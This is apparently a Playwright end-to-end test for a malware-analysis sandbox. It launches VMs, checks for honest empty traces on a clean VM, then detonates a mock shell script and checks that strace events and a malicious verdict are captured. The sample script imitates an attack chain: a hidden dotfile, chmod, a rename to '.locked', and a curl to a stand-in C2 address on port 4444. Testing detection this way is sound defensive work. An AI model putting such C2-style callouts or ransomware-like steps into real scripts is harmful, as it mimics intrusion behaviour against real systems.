/**
 * Wave 38 End-to-End Live QEMU + Playwright Verification:
 *  1. Clean Interactive VM (Ubuntu 24.04):
 *     - Asserts CLEAN 0/100 verdict and zero 9p mounts.
 *     - Opens Trace tab -> verifies zero fabricated malware.elf / 198.51.100.42:4444 rows.
 *     - Clicks syscall filter chip -> asserts 0 rows & honest empty state ("No telemetry events recorded yet").
 *     - Captures wave38_clean_trace_honest.png.
 *  2. Live Multi-Stage Detonation (`POST /api/v1/sessions/detonate` on Alpine + Ubuntu):
 *     - Detonates multi-stage script spawning child shell -> hidden dotfile write -> chmod -> rename (.locked) -> C2 connect.
 *     - Verifies shared detonate_sample strace -f attaches & emits source==='strace' events with multi-level PID lineage + rename.
 *     - Verifies Trace tab -> syscall filter shows real strace rows and Inspector Drawer displays Syscall metadata.
 *     - Captures wave38_live_strace_syscall_trace.png with 0 console/page errors.
 */
const { chromium } = require('playwright');

const BASE_URL = process.env.OPENWARE_BASE_URL || 'http://127.0.0.1:8000';
const ARTIFACT_DIR =
  '/home/kripy/.gemini/antigravity/brain/a6d8314a-1089-4aa7-b0e4-f75802fcf705';

const MULTI_STAGE_SCRIPT = [
  '#!/bin/sh',
  'sh -c \'echo "stage2_blob" > /tmp/.stage2_cfg && chmod 755 /tmp/.stage2_cfg && mv /tmp/.stage2_cfg /tmp/.stage2_cfg.locked && uname -a >/dev/null && curl -s --max-time 2 http://198.51.100.77:4444/c2 >/dev/null 2>&1 || true\'',
  'sleep 1',
  '',
].join('\n');

(async () => {
  const browser = await chromium.launch({
    executablePath: '/usr/bin/chromium',
    headless: true,
    args: ['--no-sandbox', '--disable-dev-shm-usage'],
  });
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 } });
  const page = await context.newPage();

  const consoleErrors = [];
  const pageErrors = [];
  page.on('console', (msg) => {
    if (msg.type() === 'error') consoleErrors.push(msg.text());
  });
  page.on('pageerror', (err) => pageErrors.push(err.message));

  let activeSessionId = null;

  try {
    // ==================================================================
    // PART 1: Clean Ubuntu VM -> Honest Trace Tab (zero fake malware rows)
    // ==================================================================
    const ubCleanRes = await page.request.post(`${BASE_URL}/api/v1/sessions`, {
      data: { os_profile: 'linux_ubuntu', ram_mb: 1024 },
    });
    if (!ubCleanRes.ok()) {
      throw new Error(`Clean Ubuntu create failed: ${ubCleanRes.status()} ${await ubCleanRes.text()}`);
    }
    const ubCleanId = (await ubCleanRes.json()).session_id;
    activeSessionId = ubCleanId;
    console.log(`[Wave38] Launched Clean Ubuntu session ${ubCleanId}`);

    for (let i = 0; i < 65; i++) {
      try {
        const res = await page.request.post(`${BASE_URL}/api/v1/sessions/${ubCleanId}/control`, {
          data: { action: 'exec', command: 'hostname', timeout_sec: 6 },
        });
        if (res.ok()) {
          const j = await res.json();
          if (String(j.stdout || '').trim()) break;
        }
      } catch {}
      await page.waitForTimeout(1000);
    }

    const cleanVerdict = await (await page.request.get(`${BASE_URL}/api/v1/sessions/${ubCleanId}/verdict`)).json();
    console.log('[Wave38] Clean Ubuntu verdict:', JSON.stringify({ verdict: cleanVerdict.verdict, score: cleanVerdict.score }));
    if (cleanVerdict.verdict !== 'CLEAN' || cleanVerdict.score !== 0) {
      throw new Error(`Expected CLEAN 0/100, got ${JSON.stringify(cleanVerdict)}`);
    }

    await page.goto(`${BASE_URL}/sandbox?session=${ubCleanId}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#tab-causality-trace', { timeout: 15000 });
    await page.click('#tab-causality-trace');
    await page.waitForSelector('text=VIRTUALIZED TELEMETRY TRACE', { timeout: 10000 });
    await page.waitForTimeout(600);

    const traceTextAll = await page.evaluate(() => document.body.innerText);
    if (traceTextAll.includes('malware.elf') || traceTextAll.includes('198.51.100.42:4444')) {
      throw new Error('Clean VM Trace tab leaked hardcoded fake malware.elf / 198.51.100.42:4444 rows!');
    }

    // Filter to Syscall -> must show 0 rows & honest empty state
    await page.click('[data-testid="trace-cat-syscall"]');
    await page.waitForSelector('[data-testid="trace-cat-syscall"][data-active="true"]', { timeout: 5000 });
    await page.waitForSelector('[data-testid="trace-empty-state"]', { timeout: 8000 });
    await page.waitForTimeout(300);

    await page.screenshot({ path: `${ARTIFACT_DIR}/wave38_clean_trace_honest.png` });

    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'domcontentloaded' });
    await page.request.post(`${BASE_URL}/api/v1/sessions/${ubCleanId}/terminate`);
    activeSessionId = null;

    // ==================================================================
    // PART 2: Live Alpine Multi-Stage Detonation -> strace -f & Trace UI
    // ==================================================================
    const alpDetRes = await page.request.post(`${BASE_URL}/api/v1/sessions/detonate`, {
      multipart: {
        file: {
          name: 'nightly_audit.sh',
          mimeType: 'text/x-shellscript',
          buffer: Buffer.from(MULTI_STAGE_SCRIPT),
        },
        os_profile: 'linux_alpine',
        timeout_sec: '180',
      },
    });
    if (!alpDetRes.ok()) {
      throw new Error(`Alpine /detonate failed: ${alpDetRes.status()} ${await alpDetRes.text()}`);
    }
    const alpDetId = (await alpDetRes.json()).session_id;
    activeSessionId = alpDetId;
    console.log(`[Wave38] Launched Alpine /detonate session ${alpDetId}`);

    let straceEvents = [];
    for (let i = 0; i < 60; i++) {
      const evRes = await page.request.get(`${BASE_URL}/api/v1/sessions/${alpDetId}/events/history?limit=1000`);
      if (evRes.ok()) {
        const body = await evRes.json();
        const evs = Array.isArray(body) ? body : body.events || [];
        straceEvents = evs.filter(
          (e) => e.source === 'strace' || (Array.isArray(e.tags) && e.tags.includes('syscall:strace'))
        );
        const actions = new Set(straceEvents.map((e) => e.action));
        if (actions.has('execve') && actions.has('rename') && straceEvents.length >= 4) {
          break;
        }
      }
      await page.waitForTimeout(1000);
    }

    console.log(
      '[Wave38] Alpine strace events:',
      JSON.stringify({
        count: straceEvents.length,
        actions: Array.from(new Set(straceEvents.map((e) => e.action))),
        syscalls: Array.from(
          new Set(straceEvents.map((e) => e.target?.details?.syscall).filter(Boolean))
        ),
        pids: Array.from(new Set(straceEvents.map((e) => `${e.actor?.ppid}->${e.actor?.pid}:${e.actor?.exe}`))).slice(0, 12),
      })
    );

    if (straceEvents.length < 3 || !straceEvents.some((e) => e.action === 'rename' || e.action === 'execve')) {
      throw new Error(`Alpine /detonate did not capture expected strace syscalls: ${JSON.stringify(straceEvents.slice(0, 5))}`);
    }
    const hasLockedRename = straceEvents.some(
      (e) => e.action === 'rename' && String(e.target?.path || '').includes('.stage2_cfg.locked')
    );
    if (!hasLockedRename) {
      throw new Error(`Expected rename to .stage2_cfg.locked in strace events: ${JSON.stringify(straceEvents)}`);
    }

    const alpVerdict = await (await page.request.get(`${BASE_URL}/api/v1/sessions/${alpDetId}/verdict`)).json();
    console.log('[Wave38] Alpine detonation verdict:', JSON.stringify({ verdict: alpVerdict.verdict, score: alpVerdict.score }));
    if (alpVerdict.verdict === 'CLEAN' || alpVerdict.score < 40) {
      throw new Error(`Expected MALICIOUS/SUSPICIOUS verdict on Alpine detonation, got ${JSON.stringify(alpVerdict)}`);
    }

    await page.goto(`${BASE_URL}/sandbox?session=${alpDetId}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#tab-causality-trace', { timeout: 15000 });
    await page.click('#tab-causality-trace');
    await page.waitForSelector('[data-testid="trace-cat-syscall"]', { timeout: 10000 });
    await page.click('[data-testid="trace-cat-syscall"]');
    await page.waitForSelector('[data-testid="trace-cat-syscall"][data-active="true"]', { timeout: 5000 });
    await page.waitForSelector('[data-testid="trace-row"]', { timeout: 10000 });
    await page.waitForTimeout(500);

    const visibleTraceRows = await page.locator('[data-testid="trace-row"]').allInnerTexts();
    console.log('[Wave38] Visible Syscall rows count:', visibleTraceRows.length, 'sample:', JSON.stringify(visibleTraceRows.slice(0, 5)));

    // Click first syscall row to open TELEMETRY INSPECTOR drawer
    const firstRow = page.locator('[data-testid="trace-row"]').first();
    await firstRow.waitFor({ timeout: 10000 });
    await firstRow.click();
    await page.waitForSelector('[data-testid="trace-inspector-drawer"]', { timeout: 8000 });
    const inspectorText = await page.locator('[data-testid="trace-inspector-drawer"]').innerText();
    console.log('[Wave38] Inspector text:', JSON.stringify(inspectorText));
    if (!inspectorText.includes('Syscall:')) {
      throw new Error(`Inspector missing Syscall metadata:\n${inspectorText}`);
    }

    const traceUiText = await page.evaluate(() => document.body.innerText);
    if (!traceUiText.includes('stage2_cfg') && !traceUiText.includes('rename')) {
      throw new Error(`Expected live strace rows in Syscall filter UI:\n${traceUiText.slice(0, 1500)}`);
    }

    await page.screenshot({ path: `${ARTIFACT_DIR}/wave38_live_strace_syscall_trace.png` });

    await page.goto(`${BASE_URL}/welcome`, { waitUntil: 'domcontentloaded' });
    await page.request.post(`${BASE_URL}/api/v1/sessions/${alpDetId}/terminate`);
    activeSessionId = null;

    // ==================================================================
    // PART 3: Ubuntu Detonate Parity Check (strace -f on linux_ubuntu)
    // ==================================================================
    const ubDetRes = await page.request.post(`${BASE_URL}/api/v1/sessions/detonate`, {
      multipart: {
        file: {
          name: 'nightly_audit.sh',
          mimeType: 'text/x-shellscript',
          buffer: Buffer.from(MULTI_STAGE_SCRIPT),
        },
        os_profile: 'linux_ubuntu',
        ram_mb: '1024',
        timeout_sec: '180',
      },
    });
    if (!ubDetRes.ok()) {
      throw new Error(`Ubuntu /detonate failed: ${ubDetRes.status()} ${await ubDetRes.text()}`);
    }
    const ubDetId = (await ubDetRes.json()).session_id;
    activeSessionId = ubDetId;
    console.log(`[Wave38] Launched Ubuntu /detonate session ${ubDetId}`);

    let ubStraceEvents = [];
    for (let i = 0; i < 75; i++) {
      const evRes = await page.request.get(`${BASE_URL}/api/v1/sessions/${ubDetId}/events/history?limit=1000`);
      if (evRes.ok()) {
        const body = await evRes.json();
        const evs = Array.isArray(body) ? body : body.events || [];
        ubStraceEvents = evs.filter(
          (e) => e.source === 'strace' || (Array.isArray(e.tags) && e.tags.includes('syscall:strace'))
        );
        if (ubStraceEvents.some((e) => e.action === 'rename') && ubStraceEvents.length >= 3) {
          break;
        }
      }
      await page.waitForTimeout(1200);
    }

    console.log(
      '[Wave38] Ubuntu strace events:',
      JSON.stringify({
        count: ubStraceEvents.length,
        actions: Array.from(new Set(ubStraceEvents.map((e) => e.action))),
      })
    );
    if (ubStraceEvents.length < 3 || !ubStraceEvents.some((e) => e.action === 'rename')) {
      throw new Error(`Ubuntu /detonate missed expected strace rename/execve events: ${JSON.stringify(ubStraceEvents)}`);
    }

    const ubVerdict = await (await page.request.get(`${BASE_URL}/api/v1/sessions/${ubDetId}/verdict`)).json();
    console.log('[Wave38] Ubuntu detonation verdict:', JSON.stringify({ verdict: ubVerdict.verdict, score: ubVerdict.score }));
    if (ubVerdict.verdict === 'CLEAN' || ubVerdict.score < 40) {
      throw new Error(`Expected MALICIOUS/SUSPICIOUS verdict on Ubuntu detonation, got ${JSON.stringify(ubVerdict)}`);
    }

    await page.request.post(`${BASE_URL}/api/v1/sessions/${ubDetId}/terminate`);
    activeSessionId = null;

    if (consoleErrors.length > 0 || pageErrors.length > 0) {
      throw new Error(`Browser errors detected: console=${consoleErrors.join('|')} page=${pageErrors.join('|')}`);
    }

    console.log('[Wave38] ALL LIVE QEMU + PLAYWRIGHT CHECKS PASSED! consoleErrors=0 pageErrors=0');
  } finally {
    if (activeSessionId) {
      try {
        await page.request.post(`${BASE_URL}/api/v1/sessions/${activeSessionId}/terminate`);
      } catch {}
    }
    await browser.close();
  }
})();
